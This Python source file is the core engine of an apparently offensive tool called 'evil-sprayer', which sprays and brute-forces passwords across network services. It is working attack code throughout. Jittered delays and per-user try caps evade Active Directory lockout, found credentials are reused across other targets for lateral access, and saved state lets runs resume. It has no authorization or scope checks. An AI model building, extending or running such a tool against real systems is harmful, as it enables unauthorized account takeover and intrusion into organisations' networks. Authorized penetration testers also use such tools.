"""The credential spray / brute-force engine.

This is the core of evil-sprayer. It drives the per-protocol checkers with three
guarantees the user asked for:

  * ANTI-LOCKOUT: a configurable inter-attempt delay (+jitter), an optional cap
    of tries per username (counted globally, because AD account lockout counts
    failed logons across the whole domain), optional pauses every N attempts,
    and stop-on-success so a solved account is never hammered further.
  * DEDUP: the same (host, port, user, password) is never tried twice, and a
    user already solved on a target is skipped.
  * CREDENTIAL REUSE: once a (user, password) works anywhere, it can be sprayed
    across every other target/service to find lateral access.

Default loop order is PASSWORD-OUTER ("spray"): one password tried across all
users per round, which is the lockout-safe pattern. `mode="brute"` flips to
user-outer, all passwords per user.

The sleeper and the checker map are injectable, so the whole engine is unit-
tested deterministically without sleeping or touching the network.
"""
from __future__ import annotations

import time
from collections import Counter
from dataclasses import dataclass, field

from .checkers import CHECKERS, CredResult


@dataclass(frozen=True)
class Target:
    host: str
    port: int
    service: str


@dataclass
class Policy:
    delay: float = 0.0                      # seconds between attempts
    jitter: float = 0.0                     # added random 0..jitter per attempt
    max_tries_per_user: int | None = None   # lockout guard (per username, global)
    stop_on_success: bool = True            # skip a user once solved on a target
    pause_every: int | None = None          # pause after this many attempts
    pause_seconds: float = 0.0


@dataclass
class SprayStats:
    attempts: int = 0
    skipped_dedup: int = 0
    skipped_solved: int = 0
    skipped_lockout: int = 0
    valid: int = 0


class SprayEngine:
    def __init__(self, *, checkers=None, policy: Policy | None = None,
                 sleeper=time.sleep, rng=None):
        self.checkers = checkers if checkers is not None else CHECKERS
        self.policy = policy or Policy()
        self._sleep = sleeper
        self._rng = rng
        self._tried: set[tuple[str, int, str, str]] = set()
        self._solved: set[tuple[str, int, str]] = set()
        self._attempts: Counter[str] = Counter()
        self.found: list[CredResult] = []
        self.log: list[CredResult] = []
        self.stats = SprayStats()

    # -- internals ----------------------------------------------------------

    def _pause_and_delay(self) -> None:
        if self.policy.pause_every and self.stats.attempts % self.policy.pause_every == 0:
            if self.policy.pause_seconds:
                self._sleep(self.policy.pause_seconds)
        delay = self.policy.delay
        if self.policy.jitter and self._rng is not None:
            delay += self._rng.uniform(0, self.policy.jitter)
        if delay:
            self._sleep(delay)

    def _try(self, target: Target, user: str, password: str) -> CredResult | None:
        ukey = user.lower()
        pkey = (target.host, target.port, ukey, password)

        if pkey in self._tried:                              # dedup
            self.stats.skipped_dedup += 1
            return None
        if self.policy.stop_on_success and (target.host, target.port, ukey) in self._solved:
            self.stats.skipped_solved += 1
            return None
        if (self.policy.max_tries_per_user is not None
                and self._attempts[ukey] >= self.policy.max_tries_per_user):
            self.stats.skipped_lockout += 1                  # lockout guard
            return None
        checker = self.checkers.get(target.service)
        if checker is None:
            return None

        self._tried.add(pkey)
        self._attempts[ukey] += 1
        self.stats.attempts += 1

        res = checker(target.host, user, password, port=target.port)
        self.log.append(res)
        if res.valid:
            self._solved.add((target.host, target.port, ukey))
            self.found.append(res)
            self.stats.valid += 1
        self._pause_and_delay()
        return res

    # -- public API ---------------------------------------------------------

    def spray(self, targets: list[Target], users: list[str],
              passwords: list[str], *, mode: str = "spray") -> list[CredResult]:
        """Run the attack. 'spray' = password-outer (lockout-safe), 'brute' =
        user-outer. Returns the valid CredResults found in this call."""
        before = len(self.found)
        if mode == "brute":
            for t in targets:
                for u in users:
                    for p in passwords:
                        if (self.policy.stop_on_success
                                and (t.host, t.port, u.lower()) in self._solved):
                            break
                        self._try(t, u, p)
        else:  # spray (default): one password across all users per round
            for p in passwords:
                for t in targets:
                    for u in users:
                        self._try(t, u, p)
        return self.found[before:]

    def reuse(self, targets: list[Target]) -> list[CredResult]:
        """Spray every already-found (user, password) across the given targets,
        to discover credential reuse / lateral access."""
        creds = {(r.username, r.password) for r in self.found}
        before = len(self.found)
        for t in targets:
            for user, password in sorted(creds):
                self._try(t, user, password)
        return self.found[before:]

    # -- state persistence (resume) ----------------------------------------

    def snapshot(self) -> dict:
        """Serialisable state so a run can be stopped and resumed."""
        return {
            "tried": [list(k) for k in self._tried],
            "solved": [list(k) for k in self._solved],
            "attempts": dict(self._attempts),
            "found": [{
                "service": r.service, "host": r.host, "port": r.port,
                "username": r.username, "password": r.password,
                "valid": r.valid, "note": r.note,
            } for r in self.found],
            "stats": vars(self.stats),
        }

    def restore(self, data: dict) -> None:
        """Seed this engine from a snapshot() dict (prior run), so already-tried
        pairs and solved users are skipped and found creds carry forward."""
        for t in data.get("tried", []):
            self._tried.add((t[0], int(t[1]), t[2], t[3]))
        for s in data.get("solved", []):
            self._solved.add((s[0], int(s[1]), s[2]))
        for u, n in data.get("attempts", {}).items():
            self._attempts[u] = int(n)
        for r in data.get("found", []):
            self.found.append(CredResult(
                r["service"], r["host"], int(r["port"]),
                r["username"], r["password"], bool(r["valid"]), r.get("note", "")))
        st = data.get("stats", {})
        for k, v in st.items():
            if hasattr(self.stats, k):
                setattr(self.stats, k, int(v))
